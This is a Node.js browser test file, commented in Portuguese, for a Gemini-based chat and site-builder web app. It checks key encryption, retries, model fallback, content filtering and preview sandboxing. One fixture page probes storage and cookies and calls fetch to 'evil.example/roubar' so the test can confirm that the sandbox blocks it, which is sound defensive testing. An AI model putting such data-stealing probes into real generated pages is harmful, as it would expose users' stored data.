'use strict';
// v0.73.0: a versão web num Chrome/Chromium de verdade, com o Gemini de mentira (o fetch da página trocado só para o
// endereço do Google; a rede do teste não sai). O que precisa valer: a chave some da tela depois de guardada e fica só
// cifrada; a chave ruim é recusada; o erro passageiro repete sozinho e a resposta cortada continua de onde parou; o
// filtro esconde o palavrão; o ultra usa o pro pensando no máximo e cai para o flash sem cota; o modo contínuo (v0.84.0)
// segue em outro modelo quando a cota acaba no meio da resposta; desligado, o "Continuar" segue depois de um erro; o
// site criado roda isolado (sem o armazenamento do app e sem rede); apagar a chave apaga.
const fs = require('fs');
const os = require('os');
const path = require('path');

const HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'gemini-code-web-nav-'));
process.env.HOME = HOME;
process.env.USERPROFILE = HOME;

const test = require('node:test');
const assert = require('node:assert/strict');
const { Navegador, acharNavegador } = require('../src/navegador');
const wc = require('../src/webCommands');
const Seg = require('../src/site/publico/seguranca-nucleo');

const CHROME = acharNavegador();
const pular = CHROME ? false : 'nenhum Chrome/Chromium instalado';
test.after(() => fs.rmSync(HOME, { recursive: true, force: true }));

const CHAVE = `AIza${'Ab1_-'.repeat(7)}`;
const CHAVE_RUIM = `AIza${'R'.repeat(35)}`;
const COLETOR = 'window.__erros = []; addEventListener("error", (e) => __erros.push(String(e.message))); addEventListener("unhandledrejection", (e) => __erros.push(String((e.reason && e.reason.message) || e.reason)));';
// o Gemini de mentira: a lista de modelos e as respostas da fila (__respostas), em pedaços (um por leitura)
const GEMINI_FALSO = `
window.__pedidos = []; window.__respostas = []; window.__melhoras = []; window.__daPrevia = null;
addEventListener('message', (e) => { if (e.data && e.data.daPrevia) window.__daPrevia = e.data; });
const fetchDeVerdade = window.fetch.bind(window);
window.fetch = async (url, init = {}) => {
  const u = String(url);
  if (!u.startsWith('https://generativelanguage.googleapis.com/')) return fetchDeVerdade(url, init);
  const chave = new Headers(init.headers || {}).get('x-goog-api-key');
  window.__pedidos.push({ url: u, chave, corpo: init.body ? JSON.parse(init.body) : null });
  const json = (status, o) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
  if (u.includes('/models?')) {
    if (chave === ${JSON.stringify(CHAVE_RUIM)}) return json(400, { error: { code: 400, message: 'API key not valid. Please pass a valid API key.' } });
    return json(200, { models: [
      { name: 'models/gemini-3.6-flash', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 65536 },
      { name: 'models/gemini-3.6-pro', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 65536 },
    ] });
  }
  // v0.74.0: o "Melhorar o pedido" (generateContent, sem streaming): a fila __melhoras; vazia, ele não melhora nada
  if (u.includes(':generateContent')) {
    const m = window.__melhoras.length ? window.__melhoras.shift() : { texto: '' };
    if (m.status) return json(m.status, m.corpo || {});
    return json(200, { candidates: [{ content: { parts: [{ text: m.texto }] }, finishReason: 'STOP' }] });
  }
  const r = window.__respostas.length ? window.__respostas.shift() : { sse: ['(sem resposta na fila)'] };
  if (r.status) return json(r.status, r.corpo || {});
  const enc = new TextEncoder();
  const ev = (o) => enc.encode('data: ' + JSON.stringify(o) + '\\r\\n\\r\\n');
  let i = 0;
  return new Response(new ReadableStream({ pull(c) {
    if (i < r.sse.length) { c.enqueue(ev({ candidates: [{ content: { parts: [{ text: r.sse[i++] }] } }] })); return; }
    if (r.cortar) { c.error(new TypeError('network error')); return; }
    c.enqueue(ev({ candidates: [{ content: { parts: [] }, finishReason: r.fim || 'STOP' }] })); c.close();
  } }), { status: 200, headers: { 'content-type': 'text/event-stream' } });
};
window.__falas = []; if (window.speechSynthesis) { speechSynthesis.speak = (u) => { __falas.push(u.text); }; speechSynthesis.cancel = () => {}; }
`;
// o site que a "IA" cria: conta para a página de cima o que conseguiu fazer lá dentro
const SITE = '```html\n<!doctype html><html><head><style>h1{color:#b45309}</style></head><body><h1>Padaria do João</h1><script>'
  + 'let arm = "acessou"; try { localStorage.setItem("x", "1"); } catch (e) { arm = "isolado"; }'
  + 'let cookie = "acessou"; try { document.cookie; } catch (e) { cookie = "isolado"; }'
  + 'fetch("https://evil.example/roubar").then(() => "saiu", () => "bloqueada").then((rede) => parent.postMessage({ daPrevia: true, h1: document.querySelector("h1").textContent, arm, cookie, rede }, "*"));'
  + '</script></body></html>\n```';

async function abrir(url, { largura = 1280, altura = 900, celular = false } = {}) {
  const nav = new Navegador({ executavel: CHROME, permitirLocal: true, navegacaoBarrada: () => null });
  await nav.iniciar();
  await nav.enviar('Emulation.setDeviceMetricsOverride', { width: largura, height: altura, deviceScaleFactor: 1, mobile: celular });
  await nav.enviar('Page.addScriptToEvaluateOnNewDocument', { source: COLETOR + GEMINI_FALSO });
  await nav.abrir(url);
  return nav;
}
async function js(nav, expr) {
  const r = await nav.enviar('Runtime.evaluate', { expression: expr, returnByValue: true, awaitPromise: true });
  if (r.exceptionDetails) throw new Error(`na página: ${(r.exceptionDetails.exception && r.exceptionDetails.exception.description) || r.exceptionDetails.text}`);
  return r.result ? r.result.value : undefined;
}
async function esperar(nav, expr, ms = 20000) {
  const fim = Date.now() + ms;
  while (Date.now() < fim) {
    try { if (await js(nav, expr)) return true; } catch { /* carregando */ }
    await new Promise((r) => setTimeout(r, 100));
  }
  throw new Error(`não aconteceu: ${expr}\nerros na página: ${await js(nav, 'JSON.stringify(window.__erros)').catch(() => '?')}`);
}
const texto = (nav, id) => js(nav, `document.getElementById(${JSON.stringify(id)}).textContent`);
const visivel = (nav, id) => js(nav, `!document.getElementById(${JSON.stringify(id)}).hidden`);
const clicar = (nav, id) => js(nav, `document.getElementById(${JSON.stringify(id)}).click()`);
const fila = (nav, ...respostas) => js(nav, `window.__respostas.push(...${JSON.stringify(respostas)})`);
const pedidos = (nav) => js(nav, 'window.__pedidos.map((p) => ({ url: p.url, chave: p.chave, corpo: p.corpo }))');
const enviar = async (nav, t) => { await js(nav, `document.getElementById('texto').value = ${JSON.stringify(t)}`); await js(nav, 'document.getElementById("form-conversa").requestSubmit()'); };
const lerBanco = (nav) => js(nav, `new Promise((ok) => { const r = indexedDB.open('gemini-code-web', 1); r.onsuccess = () => { const tx = r.result.transaction('cofre', 'readonly'); const c = tx.objectStore('cofre').get('chave'); const m = tx.objectStore('cofre').get('mestra'); tx.oncomplete = () => ok({ temChave: Boolean(c.result), claro: c.result ? new TextDecoder('latin1').decode(c.result.dados).includes('AIza') : false, extraivel: m.result ? m.result.extractable : null }); }; })`);

test('Gemini Code Web no navegador: a chave só de escrita, conversar (repetir, continuar, filtrar), ultra, modo contínuo, Continuar, criar site isolado e apagar', { skip: pular, timeout: 240000 }, async (t) => {
  const srv = wc.criarServidor();
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  t.after(() => srv.close());
  const nav = await abrir(`http://127.0.0.1:${srv.address().port}/`);
  t.after(() => nav.fechar());
  await esperar(nav, '!document.getElementById("sem-chave").hidden');

  // 1) a chave: a ruim é recusada (nada guardado); a boa some da tela e fica só cifrada
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await js(nav, `document.getElementById('chave').value = ${JSON.stringify(CHAVE_RUIM)}`);
  await clicar(nav, 'btn-guardar-chave');
  await esperar(nav, '/recusou essa chave/.test(document.getElementById("status").textContent)');
  assert.equal((await lerBanco(nav)).temChave, false);
  assert.equal(await js(nav, 'document.getElementById("chave").value'), '', 'o campo esvazia na hora');
  await js(nav, `document.getElementById('chave').value = ${JSON.stringify(CHAVE)}`);
  await clicar(nav, 'btn-guardar-chave');
  await esperar(nav, '/guardada e conferida com o Google/.test(document.getElementById("status").textContent)');
  assert.equal(await js(nav, 'document.getElementById("chave").value'), '');
  assert.match(await texto(nav, 'chave-estado'), /Chave guardada neste aparelho desde .*não aparece mais, nem para você/);
  assert.equal(await js(nav, `document.documentElement.outerHTML.includes(${JSON.stringify(CHAVE)}) || document.body.innerText.includes('AIzaAb1')`), false, 'a chave não está em lugar nenhum da página');
  assert.deepEqual(await lerBanco(nav), { temChave: true, claro: false, extraivel: false });
  assert.equal(await js(nav, `localStorage.length + sessionStorage.length`), 0, 'nada no localStorage');
  assert.equal(await visivel(nav, 'sem-chave'), false);

  // 2) conversar: o 503 repete sozinho; a resposta cortada no meio continua de onde parou; o palavrão aparece filtrado
  await js(nav, 'document.querySelector(".aba[data-aba=conversa]").click()');
  await fila(nav, { status: 503, corpo: { error: { message: 'The model is overloaded.' } } },
    { sse: ['Claro! Aqui vai ', 'a lista:\n\n- um', ' item'], cortar: true },
    { sse: ['\n- outro item\n\nE não, você não é um id', 'iota.'] });
  await enviar(nav, 'me dá uma lista');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 1', 60000);
  assert.equal(await js(nav, 'document.querySelector(".msg.ia .corpo").innerText.trim()'), 'Claro! Aqui vai a lista:\n\num item\noutro item\n\nE não, você não é um i*****.');
  let ps = (await pedidos(nav)).filter((p) => p.url.includes(':streamGenerateContent'));
  assert.equal(ps.length, 3);
  assert.ok(ps.every((p) => p.chave === CHAVE && !p.url.includes(CHAVE) && p.url.startsWith('https://generativelanguage.googleapis.com/v1beta/models/gemini-3.6-flash:')), 'a chave no cabeçalho, nunca na URL');
  assert.deepEqual(ps.map((p) => p.corpo.contents.length), [1, 1, 3], 'o terceiro continua do que já veio');
  assert.equal(ps[2].corpo.contents[1].parts[0].text, 'Claro! Aqui vai a lista:\n\n- um item');
  assert.deepEqual(ps[0].corpo.safetySettings, Seg.configDeSeguranca('padrao'));
  assert.ok(ps[0].corpo.systemInstruction.parts[0].text.includes(Seg.REGRAS), 'as regras de conduta vão junto');
  assert.equal(ps[0].corpo.generationConfig, undefined, 'no normal, o modelo decide quanto pensa');

  // 3) ultra: o pro pensando no máximo; sem cota (limit: 0), cai para o flash pensando no máximo e avisa
  await clicar(nav, 'ultra');
  assert.equal(await visivel(nav, 'nota-ultra'), true);
  await fila(nav, { status: 429, corpo: { error: { message: 'Quota exceeded for metric: generate_content_free_tier_requests, limit: 0, model: gemini-3.6-pro' } } }, { sse: ['Resposta pensada.'] });
  await enviar(nav, 'pensa bem');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 2', 30000);
  ps = (await pedidos(nav)).filter((p) => p.url.includes(':streamGenerateContent')).slice(-2);
  assert.match(ps[0].url, /models\/gemini-3\.6-pro:/);
  assert.deepEqual(ps[0].corpo.generationConfig, { thinkingConfig: { thinkingLevel: 'high' }, maxOutputTokens: 65536 });
  assert.match(ps[1].url, /models\/gemini-3\.6-flash:/);
  assert.deepEqual(ps[1].corpo.generationConfig, { thinkingConfig: { thinkingLevel: 'high' }, maxOutputTokens: 65536 });
  assert.match(await texto(nav, 'estado'), /gemini-3\.6-pro não tem cota na sua chave: usei o gemini-3\.6-flash, pensando no máximo/);
  assert.match(await js(nav, 'document.querySelectorAll(".msg.ia .rodape")[1].textContent'), /gemini-3\.6-flash · ultra/);
  // v0.84.0: o modo contínuo deixa de lado o pro sem cota — o próximo pedido Ultra nem tenta (não gasta um pedido)
  const antesDoLado = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Direto no flash.'] });
  await enviar(nav, 'e agora?');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 3', 30000);
  ps = (await pedidos(nav)).slice(antesDoLado).filter((p) => p.url.includes(':streamGenerateContent'));
  assert.deepEqual(ps.map((p) => /models\/(gemini-3\.6-(?:pro|flash)):/.exec(p.url)[1]), ['gemini-3.6-flash']);
  // mexer no Ultra é pedir outra tentativa: o pro volta a ser tentado
  await clicar(nav, 'ultra');
  await clicar(nav, 'ultra');
  // v0.83.0: a cota do dia do pro acabou (o Google pede "tente em 33 s", mas ela só volta à meia-noite do horário do
  // Pacífico): sem esperar, cai para o flash e avisa
  const antesDoDia = (await pedidos(nav)).length;
  await fila(nav, { status: 429, corpo: { error: { code: 429, status: 'RESOURCE_EXHAUSTED', message: 'Quota exceeded for metric: generate_content_free_tier_requests, limit: 50, model: gemini-3.6-pro. Please retry in 33s.', details: [
    { '@type': 'type.googleapis.com/google.rpc.QuotaFailure', violations: [{ quotaId: 'GenerateRequestsPerDayPerProjectPerModel-FreeTier', quotaValue: '50' }] },
    { '@type': 'type.googleapis.com/google.rpc.RetryInfo', retryDelay: '33s' }] } } }, { sse: ['Resposta do dia.'] });
  const inicioDoDia = Date.now();
  await enviar(nav, 'pensa de novo');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 4', 30000);
  assert.ok(Date.now() - inicioDoDia < 20000, 'não esperou os 33 s');
  ps = (await pedidos(nav)).slice(antesDoDia).filter((p) => p.url.includes(':streamGenerateContent'));
  assert.deepEqual(ps.map((p) => /models\/(gemini-3\.6-(?:pro|flash)):/.exec(p.url)[1]), ['gemini-3.6-pro', 'gemini-3.6-flash']);
  assert.match(await texto(nav, 'estado'), /A cota do dia do gemini-3\.6-pro acabou: usei o gemini-3\.6-flash, pensando no máximo/);
  await clicar(nav, 'ultra');

  // 4) v0.84.0: o modo contínuo (ligado por padrão) — a resposta corta e, ao continuar, a cota do flash acaba: o mesmo
  // pedido segue no pro, de onde parou, com o aviso
  const antesDaTroca = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Começo da resposta'], cortar: true }, { status: 429, corpo: { error: { message: 'Resource exhausted' } } }, { sse: [', e o pro termina.'] });
  await enviar(nav, 'explica com calma');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 5', 30000);
  assert.equal(await js(nav, 'document.querySelectorAll(".msg.ia .corpo")[4].innerText.trim()'), 'Começo da resposta, e o pro termina.');
  ps = (await pedidos(nav)).slice(antesDaTroca).filter((p) => p.url.includes(':streamGenerateContent'));
  assert.deepEqual(ps.map((p) => /models\/(gemini-3\.6-(?:pro|flash)):/.exec(p.url)[1]), ['gemini-3.6-flash', 'gemini-3.6-flash', 'gemini-3.6-pro']);
  assert.equal(ps[2].corpo.contents.at(-2).parts[0].text, 'Começo da resposta', 'o pro continua do que já veio');
  assert.equal(ps[2].chave, CHAVE);
  assert.match(await texto(nav, 'estado'), /O gemini-3\.6-flash parou: a cota dele acabou por agora\. Continuando com o gemini-3\.6-pro\./);
  assert.match(await js(nav, 'document.querySelectorAll(".msg.ia .rodape")[4].textContent'), /gemini-3\.6-pro/);
  assert.equal(await visivel(nav, 'caixa-continuar'), false);

  // com o modo contínuo desligado (Ajustes), o erro que não passa sozinho para a resposta, e o "Continuar" segue de
  // onde parou
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await clicar(nav, 'continuo');
  assert.match(await texto(nav, 'status'), /Modo contínuo: desligado/);
  await js(nav, 'document.querySelector(".aba[data-aba=conversa]").click()');
  const antesDoParou = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Começo da resposta'], cortar: true }, { status: 429, corpo: { error: { message: 'Resource exhausted' } } });
  await enviar(nav, 'explica devagar');
  await esperar(nav, '!document.getElementById("caixa-continuar").hidden', 30000);
  // v0.83.0: a frase inteira, com o que fazer (o núcleo de erros comum)
  assert.match(await texto(nav, 'erro-conversa'), /^Parou\. A cota da sua chave acabou por agora\. Espere um pouco e tente de novo/);
  ps = (await pedidos(nav)).slice(antesDoParou).filter((p) => p.url.includes(':streamGenerateContent'));
  assert.ok(ps.every((p) => p.url.includes('/gemini-3.6-flash:')), 'desligado, não troca de modelo');
  await fila(nav, { sse: [', e o fim.'] });
  await clicar(nav, 'btn-continuar');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 6', 30000);
  assert.equal(await js(nav, 'document.querySelectorAll(".msg.ia .corpo")[5].innerText.trim()'), 'Começo da resposta, e o fim.');
  assert.equal(await visivel(nav, 'caixa-continuar'), false);
  // recarregando, a conversa volta (do armazenamento deste navegador), e o ajuste também
  await js(nav, 'window.__paginaAntiga = true; location.reload()');
  await esperar(nav, '!window.__paginaAntiga && document.querySelectorAll(".msg.ia").length === 6');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg.voce").length'), 6);
  await esperar(nav, 'document.getElementById("continuo").checked === false');

  // 5) criar site: a prévia roda o código isolada (sem o armazenamento do app, sem rede); pedir mudança e voltar
  await js(nav, 'document.querySelector(".aba[data-aba=site]").click()');
  await fila(nav, { sse: [SITE.slice(0, 40), SITE.slice(40)] });
  await js(nav, 'document.getElementById("site-pedido").value = "site da padaria"; document.getElementById("form-site").requestSubmit()');
  await esperar(nav, 'window.__daPrevia !== null', 30000);
  assert.deepEqual(await js(nav, 'window.__daPrevia'), { daPrevia: true, h1: 'Padaria do João', arm: 'isolado', cookie: 'isolado', rede: 'bloqueada' });
  assert.equal(await js(nav, 'document.getElementById("site-previa").getAttribute("sandbox")'), 'allow-scripts');
  assert.match(await texto(nav, 'site-versao'), /^Versão 1 · \d+ KB$/);
  assert.equal(await visivel(nav, 'site-desfazer'), false);
  const ultimo = (await pedidos(nav)).at(-1);
  assert.match(ultimo.corpo.systemInstruction.parts[0].text, /Nunca crie uma página que imite um banco/);
  await js(nav, 'window.__daPrevia = null');
  await fila(nav, { sse: [SITE.replace('Padaria do João', 'Padaria Azul')] });
  await js(nav, 'document.getElementById("site-mudanca").value = "muda o nome"; document.getElementById("form-mudar").requestSubmit()');
  await esperar(nav, 'window.__daPrevia !== null && window.__daPrevia.h1 === "Padaria Azul"', 30000);
  assert.match((await pedidos(nav)).at(-1).corpo.contents[0].parts[0].text, /^Este é o site atual:\n```html\n<!doctype html><html><head>[\s\S]*Padaria do João[\s\S]*muda o nome$/);
  assert.match(await texto(nav, 'site-versao'), /^Versão 2 /);
  await js(nav, 'window.__daPrevia = null');
  await clicar(nav, 'site-desfazer');
  await esperar(nav, 'window.__daPrevia !== null && window.__daPrevia.h1 === "Padaria do João"');
  assert.match(await texto(nav, 'site-versao'), /^Versão 1 /);

  // 6) ajustes: a segurança "família" vai no próximo pedido; os modelos da chave aparecem na lista
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  assert.deepEqual(await js(nav, '[...document.querySelectorAll("#modelo-ultra option")].map((o) => o.textContent)'), ['Automático (gemini-3.6-pro)', 'gemini-3.6-flash', 'gemini-3.6-pro']);
  await js(nav, 'document.querySelector("input[name=seguranca][value=familia]").click()');
  await clicar(nav, 'continuo'); // e o modo contínuo volta a ligar
  assert.match(await texto(nav, 'status'), /Modo contínuo: ligado/);
  await js(nav, 'document.querySelector(".aba[data-aba=conversa]").click()');
  await fila(nav, { sse: ['ok'] });
  await enviar(nav, 'oi');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 7', 30000);
  assert.deepEqual((await pedidos(nav)).at(-1).corpo.safetySettings, Seg.configDeSeguranca('familia'));

  // 7) apagar a chave: dois toques; depois, nada guardado
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await clicar(nav, 'btn-apagar-chave');
  assert.match(await texto(nav, 'btn-apagar-chave'), /Toque de novo/);
  assert.equal((await lerBanco(nav)).temChave, true, 'um toque só não apaga');
  await clicar(nav, 'btn-apagar-chave');
  await esperar(nav, '/Nenhuma chave guardada/.test(document.getElementById("chave-estado").textContent)');
  assert.equal((await lerBanco(nav)).temChave, false);
  assert.equal(await visivel(nav, 'sem-chave'), true);
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no celular: nada sai para o lado', { skip: pular, timeout: 60000 }, async (t) => {
  const srv = wc.criarServidor();
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  t.after(() => srv.close());
  const cel = await abrir(`http://127.0.0.1:${srv.address().port}/`, { largura: 390, altura: 844, celular: true });
  t.after(() => cel.fechar());
  await esperar(cel, '!document.getElementById("sem-chave").hidden');
  for (const aba of ['conversa', 'site', 'chave', 'ajustes']) {
    await js(cel, `document.querySelector(".aba[data-aba=${aba}]").click()`);
    assert.ok(await js(cel, 'document.documentElement.scrollWidth <= 390'), `a aba ${aba} não sai para o lado`);
  }
  assert.deepEqual(await js(cel, 'window.__erros'), []);
});

// v0.74.0: o pedido melhorado, a conversa encerrada (a IA foi ofendida) e a senha do app, num Chromium de verdade
const lerLoja = (nav, loja, k) => js(nav, `new Promise((ok) => { const r = indexedDB.open('gemini-code-web', 1); r.onsuccess = () => { const tx = r.result.transaction(${JSON.stringify(loja)}, 'readonly'); const q = tx.objectStore(${JSON.stringify(loja)}).get(${JSON.stringify(k)}); tx.oncomplete = () => { const v = q.result; ok(v === undefined ? null : { cifrado: v && v.cifrado, claro: v && v.dados ? new TextDecoder('utf-8').decode(v.dados) : JSON.stringify(v), chaves: v && typeof v === 'object' ? Object.keys(v) : [] }); }; }; })`);

test('Gemini Code Web no navegador (v0.74.0): o pedido melhorado vai junto, a conversa encerrada trava (também depois de recarregar), e a senha do app tranca tudo', { skip: pular, timeout: 240000 }, async (t) => {
  const Mel = require('../src/site/publico/melhorar-nucleo');
  const srv = wc.criarServidor();
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  t.after(() => srv.close());
  const nav = await abrir(`http://127.0.0.1:${srv.address().port}/`);
  t.after(() => nav.fechar());
  await esperar(nav, '!document.getElementById("sem-chave").hidden');
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await js(nav, `document.getElementById('chave').value = ${JSON.stringify(CHAVE)}`);
  await clicar(nav, 'btn-guardar-chave');
  await esperar(nav, '/guardada e conferida/.test(document.getElementById("status").textContent)');
  await js(nav, 'document.querySelector(".aba[data-aba=conversa]").click()');

  // 1) melhorar o pedido: a fala mostra o original; o melhorado fica embaixo (fechado); a IA recebe os dois
  const MELHORADO = 'Explique em 3 passos curtos como fazer café coado, com as medidas de pó e água.';
  await js(nav, `window.__melhoras.push({ texto: ${JSON.stringify(MELHORADO)} })`);
  await fila(nav, { sse: ['Passo 1: ferva a água.'] });
  await enviar(nav, 'como faz café');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 1', 30000);
  assert.equal(await js(nav, 'document.querySelector(".msg.voce").textContent'), 'como faz café');
  assert.equal(await js(nav, 'document.querySelector(".msg.voce + details.melhorado p").textContent'), MELHORADO);
  assert.equal(await js(nav, 'document.querySelector("details.melhorado").open'), false, 'fechado: a conversa fica limpa');
  const ps = await pedidos(nav);
  const melhora = ps.find((p) => p.url.includes(':generateContent'));
  assert.ok(melhora && melhora.chave === CHAVE && !melhora.url.includes(CHAVE));
  assert.match(melhora.corpo.systemInstruction.parts[0].text, /NÃO responda o pedido/);
  assert.equal(melhora.corpo.contents[0].parts[0].text, '⟦como faz café⟧');
  const stream = ps.filter((p) => p.url.includes(':streamGenerateContent')).at(-1);
  assert.equal(stream.corpo.contents.at(-1).parts[0].text, Mel.juntar('como faz café', MELHORADO), 'a IA recebe o original e o melhorado');

  // 2) a IA encerra a conversa (a marca vem partida em dois pedaços): a marca não aparece; a caixa trava
  await fila(nav, { sse: ['Entendo, mas não vou continuar assim. Vou encerrar esta conversa por aqui. [ENCER', 'RAR CONVERSA]'] });
  await enviar(nav, 'seu inútil');
  await esperar(nav, '!document.getElementById("caixa-encerrada").hidden', 30000);
  const resposta = await js(nav, '[...document.querySelectorAll(".msg.ia .corpo")].at(-1).innerText');
  assert.equal(resposta.trim(), 'Entendo, mas não vou continuar assim. Vou encerrar esta conversa por aqui.');
  assert.ok(!(await js(nav, 'document.body.innerText')).includes('ENCERRAR'), 'a marca nunca aparece');
  assert.equal(await js(nav, 'document.getElementById("texto").disabled'), true);
  assert.equal(await js(nav, 'document.getElementById("btn-enviar").disabled'), true);
  const antes = (await pedidos(nav)).length;
  await js(nav, 'document.getElementById("form-conversa").requestSubmit()');
  assert.equal((await pedidos(nav)).length, antes, 'nada sai de uma conversa encerrada');
  // recarregando, continua encerrada (o estado está na própria conversa guardada)
  await js(nav, 'window.__paginaAntiga = true; location.reload()');
  await esperar(nav, '!window.__paginaAntiga && !document.getElementById("caixa-encerrada").hidden');
  assert.equal(await js(nav, 'document.getElementById("texto").disabled'), true);
  // só uma conversa nova continua
  await clicar(nav, 'btn-nova-encerrada');
  assert.equal(await visivel(nav, 'caixa-encerrada'), false);
  assert.equal(await js(nav, 'document.getElementById("texto").disabled'), false);
  assert.equal(await js(nav, 'document.querySelectorAll(".msg").length'), 0);
  await fila(nav, { sse: ['Olá! Como posso ajudar?'] });
  await enviar(nav, 'oi');
  await esperar(nav, 'document.querySelectorAll(".msg.ia .rodape").length === 1', 30000);

  // 3) tudo cifrado no IndexedDB (a conversa, os ajustes): nada em texto
  const conv = await lerLoja(nav, 'dados', 'conversa');
  assert.equal(conv.cifrado, 2);
  assert.ok(!conv.claro.includes('Olá') && !conv.claro.includes('oi'), 'a conversa não está em texto no armazenamento');
  const lista = await lerLoja(nav, 'dados', 'modelos');
  assert.equal(lista.cifrado, 2);
  assert.ok(!lista.claro.includes('gemini-3.6'), 'nem a lista de modelos fica em texto');

  // 4) a senha do app: as duas diferentes não valem; pondo, a mestra do navegador sai
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await js(nav, `document.getElementById('senha-nova').value = 'senha forte 123'; document.getElementById('senha-repetir').value = 'senha forte 124'; document.getElementById('form-senha').requestSubmit()`);
  await esperar(nav, '/não são iguais/.test(document.getElementById("status").textContent)');
  await js(nav, `document.getElementById('senha-nova').value = 'senha forte 123'; document.getElementById('senha-repetir').value = 'senha forte 123'; document.getElementById('form-senha').requestSubmit()`);
  await esperar(nav, '/só abrem com a senha do app/.test(document.getElementById("status").textContent)', 30000);
  assert.equal(await js(nav, 'document.getElementById("senha-nova").value + document.getElementById("senha-repetir").value'), '', 'os campos esvaziam');
  assert.equal(await lerLoja(nav, 'cofre', 'mestra'), null);
  assert.deepEqual((await lerLoja(nav, 'cofre', 'senha')).chaves.sort(), ['sal', 'voltas']);
  assert.equal(await visivel(nav, 'btn-trancar'), true);
  // recarregando: trancado — sem as abas, sem a conversa; a senha errada espera; a certa abre tudo
  await js(nav, 'window.__paginaAntiga = true; location.reload()');
  await esperar(nav, '!window.__paginaAntiga && !document.getElementById("trava").hidden', 30000);
  assert.equal(await js(nav, 'document.querySelector(".abas").hidden'), true);
  assert.equal(await js(nav, 'document.querySelectorAll(".msg").length'), 0);
  assert.equal(await visivel(nav, 'aba-conversa'), false);
  await js(nav, `document.getElementById('senha-abrir').value = 'errada'; document.getElementById('form-destrancar').requestSubmit()`);
  await esperar(nav, '/Senha errada/.test(document.getElementById("trava-erro").textContent)', 30000);
  assert.equal(await js(nav, 'document.getElementById("btn-destrancar").disabled'), true, 'espera antes da próxima tentativa');
  await esperar(nav, '!document.getElementById("btn-destrancar").disabled', 5000);
  await js(nav, `document.getElementById('senha-abrir').value = 'senha forte 123'; document.getElementById('form-destrancar').requestSubmit()`);
  await esperar(nav, 'document.getElementById("trava").hidden && document.querySelectorAll(".msg.ia").length === 1', 30000);
  assert.equal(await js(nav, 'document.querySelector(".msg.ia .corpo").innerText.trim()'), 'Olá! Como posso ajudar?');
  // trancar agora: a conversa some da tela
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await clicar(nav, 'btn-trancar');
  await esperar(nav, '!document.getElementById("trava").hidden && document.querySelectorAll(".msg").length === 0');
  // esqueceu a senha: dois toques apagam tudo, e o app volta ao começo
  await clicar(nav, 'btn-esqueci');
  assert.equal(await visivel(nav, 'trava'), true, 'um toque só não apaga');
  await clicar(nav, 'btn-esqueci');
  await esperar(nav, 'document.getElementById("trava").hidden && !document.getElementById("sem-chave").hidden');
  assert.equal(await lerLoja(nav, 'cofre', 'senha'), null);
  assert.equal(await lerLoja(nav, 'dados', 'conversa'), null);
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});
